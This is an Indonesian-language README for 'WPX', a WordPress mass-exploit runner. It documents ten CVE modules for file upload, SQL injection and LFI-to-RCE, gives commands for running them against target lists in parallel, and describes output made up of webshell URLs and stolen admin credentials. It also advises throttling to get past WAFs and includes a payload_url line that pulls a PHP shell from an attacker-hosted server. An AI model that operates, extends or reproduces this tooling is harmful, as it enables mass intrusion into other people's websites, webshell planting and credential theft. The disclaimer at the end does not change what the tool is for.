================================================================================
  WPX — WordPress Mass Exploit Runner
  CreatedBy : JayaXploit
================================================================================

  Toolkit exploit WordPress: auto-discover function per CVE, jalanin ke satu
  atau banyak target, output cuma webshell URL / credentials yang berhasil
  didapat. Didesain modular—tambah CVE baru cukup drop satu file ke function/.

--------------------------------------------------------------------------------
  DAFTAR ISI
--------------------------------------------------------------------------------
  1. Requirements
  2. Instalasi
  3. Struktur Folder
  4. Usage (main.py)
  5. Format Output
  6. Daftar CVE
  7. Menambah CVE Baru (kontrak function)
  8. Catatan Penting
  9. Disclaimer

--------------------------------------------------------------------------------
  1. REQUIREMENTS
--------------------------------------------------------------------------------
  - Python 3.8+
  - pip packages:
      requests          (wajib untuk hampir semua function)
      beautifulsoup4    (wajib untuk cve_2026_15748, cve_2026_12227)
      httpx             (wajib untuk cve_2026_119977)
      pymysql           (opsional, untuk cve_2026_119977 create_admin)
      h2spacex          (opsional, untuk cve_2026_119977 single-packet race)
      urllib3           (biasanya sudah ikut requests)

  Install:
      pip install -r requirements.txt

  Atau manual:
      pip install requests beautifulsoup4 httpx
      pip install pymysql h2spacex         # opsional

--------------------------------------------------------------------------------
  2. INSTALASI
--------------------------------------------------------------------------------
  1. Clone / extract folder WPX.
  2. Masuk ke folder:
         cd WPX
  3. Install dependencies:
         pip install -r requirements.txt
  4. Cek function yang ke-discover:
         python main.py --list-functions
  5. Siap dipake.

  Kalau `--list-functions` kosong atau ada yang nggak muncul, cek error import
  di stderr—biasanya dependency kurang (contoh: bs4 belum keinstall).

--------------------------------------------------------------------------------
  3. STRUKTUR FOLDER
--------------------------------------------------------------------------------
  WPX/
  ├── main.py                # runner utama
  ├── README.txt             # file ini
  ├── requirements.txt       # daftar dependency
  └── function/
      ├── __init__.py
      ├── cve_2026_3891.py
      ├── cve_2026_3844.py
      ├── cve_2026_63030.py
      ├── cve_2026_85097.py
      ├── cve_2026_87902.py
      ├── cve_2026_103085.py
      ├── cve_2026_119977.py
      ├── cve_2026_12227.py
      ├── cve_2026_14282.py
      └── cve_2026_15748.py

  main.py otomatis scan folder function/—nggak perlu edit apapun kalau nambah
  CVE baru. Cukup drop file `cve_2026_xxxxx.py` dengan `exploit()`, langsung
  ke-discover.

--------------------------------------------------------------------------------
  4. USAGE (main.py)
--------------------------------------------------------------------------------
  Basic:
      python main.py -u https://target.com
      python main.py -l targets.txt

  Pilihan lengkap:
      -u, --url URL           Target tunggal
      -l, --list FILE         File berisi daftar target (satu per baris)
      -f, --function NAME     Jalanin cuma function tertentu (bisa diulang)
      -t, --threads N         Paralel target (default: 5)
      --timeout N             Override timeout per-request
      -o, --output FILE       Simpen hasil (shell + creds) ke file
      -v, --verbose           Print status per-function ke stderr
      -q, --quiet             Suppress banner, progress, summary
      --list-functions        Tampilkan semua function yang ke-discover

  Contoh:
      # single target, semua function
      python main.py -u https://target.com

      # verbose—liat function mana yang jalan
      python main.py -u target.com -v

      # dari file, 10 thread paralel
      python main.py -l targets.txt -t 10

      # cuma CVE tertentu
      python main.py -u target.com -f cve_2026_85097 -f cve_2026_3891

      # simpen hasil ke file
      python main.py -l targets.txt -o results.txt

      # liat function apa aja yang ke-discover
      python main.py --list-functions

  Exit codes:
      0    ada hasil (shell atau creds)
      1    nggak ada hasil
      2    error (no function, no target, dll)
      130  interrupted (Ctrl+C)

--------------------------------------------------------------------------------
  5. FORMAT OUTPUT
--------------------------------------------------------------------------------
  stdout bersih—cuma hasil, dikelompokkan per CVE. CVE tanpa hasil di-skip.

      cve_2026_3891
               |---- http://target/wp-content/plugins/.../woocommerce.php
      cve_2026_63030
               |---- admin:pass123
               |---- manager:pass456

  Progress bar + banner + summary ke stderr, jadi:
      python main.py -l targets.txt > results.txt
  dapet file bersih tanpa noise.

  Kalau pakai `-o results.txt`, hasil ditulis flat (tanpa grouping):
      http://target/path/shell.php
      admin:pass123
      manager:pass456

--------------------------------------------------------------------------------
  6. DAFTAR CVE
--------------------------------------------------------------------------------
  cve_2026_3891     Pix for WooCommerce <= 1.5.0
                    Unauthenticated Arbitrary File Upload -> RCE
                    Output: shell URL

  cve_2026_3844     Breeze Cache <= 2.4.4
                    Gravatar Upload -> Arbitrary File Upload
                    Output: shell URL (butuh payload_url, lihat catatan)

  cve_2026_63030    WordPress REST Batch SQLi + Customizer Changeset Re-entry
                    Privilege Escalation
                    Output: admin credentials

  cve_2026_85097    Bricksforge
                    Unauthenticated File Upload -> RCE
                    Output: shell URL

  cve_2026_87902    WordPress LFI -> PEAR RCE
                    Output: RCE via /tmp config (shell_path, bukan shell_url)

  cve_2026_103085   WP User Manager <= 2.9.20
                    Stripe Registration Privilege Escalation
                    Output: admin credentials

  cve_2026_119977   WordPress Upgrade-Window RCE (TOCTOU)
                    Output: admin credentials + shell URL (mu-plugin)
                    CATATAN: butuh authorized=True, lihat bagian 8

  cve_2026_12227    Visual Composer <= 45.16.0
                    LFI via vcv-template -> pearcmd RCE
                    Output: shell URL atau /tmp path

  cve_2026_14282    GoDAM (WPForms field godam_record)
                    Unauthenticated File Upload -> RCE
                    Output: shell URL

  cve_2026_15748    Forminator <= 1.56.1
                    Forged Upload Field -> RCE
                    Output: shell URL

  Function yang TIDAK ada (bukan WordPress):
  - CVE-2026-111497   Node.js Brotli Decoder OOB Write

--------------------------------------------------------------------------------
  7. MENAMBAH CVE BARU (KONTRAK FUNCTION)
--------------------------------------------------------------------------------
  Drop file `function/cve_2026_xxxxx.py` dengan struktur minimal:

      # function/cve_2026_xxxxx.py

      VULN_ID        = "CVE-2026-XXXXX"     # wajib, dipakai buat grouping
      VULN_NAME      = "Nama CVE"           # opsional, buat display
      DEFAULT_TIMEOUT = 15                  # opsional

      def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
                  **kwargs):
          """
          Returns dict dengan keys:
              success  (bool)    -- ada hasil positif
              rce      (bool)    -- code execution confirmed
              target   (str)
              vuln     (str)     -- VULN_ID
              output   (str)     -- human-readable summary
              details  (dict)    -- shell_url + data + info
              error    (str|None)
          """
          return {
              "success": False,
              "rce": False,
              "target": target,
              "vuln": VULN_ID,
              "output": "",
              "details": {"shell_url": None, "uploaded": False, "data": []},
              "error": "not implemented",
          }

  Kontrak output:
      details["shell_url"]  = URL webshell (kalau berhasil ditanam)
      details["data"]       = list of dict {username, password, email, ...}
      details["uploaded"]   = bool, file landed on disk
      rce                   = bool, code execution confirmed

  main.py baca:
      - details["shell_url"] -> print sebagai shell URL
      - details["data"]      -> print username:password per entry
      - VULN_ID              -> grouping di output

  Nggak perlu daftar di main.py—auto-discover lewat pkgutil.

--------------------------------------------------------------------------------
  8. CATATAN PENTING
--------------------------------------------------------------------------------
  - Beberapa function punya dependency opsional:
      * cve_2026_15748  -> bs4 (wajib)
      * cve_2026_12227  -> bs4 (wajib)
      * cve_2026_119977 -> httpx (wajib), pymysql (opsional), h2spacex (opsional)

  - cve_2026_3844 butuh `payload_url`:
      Function ini nge-fetch payload dari URL publik. Kamu harus host PHP
      shell sendiri, terus pass:
          exploit(target, payload_url="https://your.host/shell.php")
      Tanpa payload_url, function return error dengan instruksi.

  - cve_2026_119977 butuh `authorized=True`:
      Function ini TOCTOU race di upgrade window—sensitif. Default
      authorized=False. Harus explicit pass authorized=True buat jalanin.
      main.py TIDAK pass authorized=True secara default (etika).

  - cve_2026_87902: shell di /tmp, bukan web-accessible. Output shell_url=None,
    tapi details["shell_path"] ada. Output di main.py = shell_path (kalau
    tersedia).

  - cve_2026_12227: sama—kalau autowrite gagal, shell di /tmp. shell_url=None,
    shell_path ada.

  - Function yang output credentials (bukan shell):
      cve_2026_63030, cve_2026_103085, cve_2026_119977
    main.py print `username:password`.

  - Rate limit: main.py pakai thread pool untuk target. Buat mass scan,
    turunin `-t` kalau kena WAF. Beberapa function punya retry internal.

  - Progress bar di stderr, bukan stdout. Redirect stdout ke file aman.

--------------------------------------------------------------------------------
  9. DISCLAIMER
--------------------------------------------------------------------------------
  Tool ini dibuat untuk authorized security testing dan educational purposes.

  Penggunaan terhadap sistem tanpa izin tertulis adalah ILLEGAL dan bisa
  dikenakan sanksi pidana. Pastikan kamu punya izin eksplisit sebelum
  menjalankan tool ini terhadap target apapun.

  Author tidak bertanggung jawab atas penyalahgunaan tool ini.

  CreatedBy : JayaXploit
================================================================================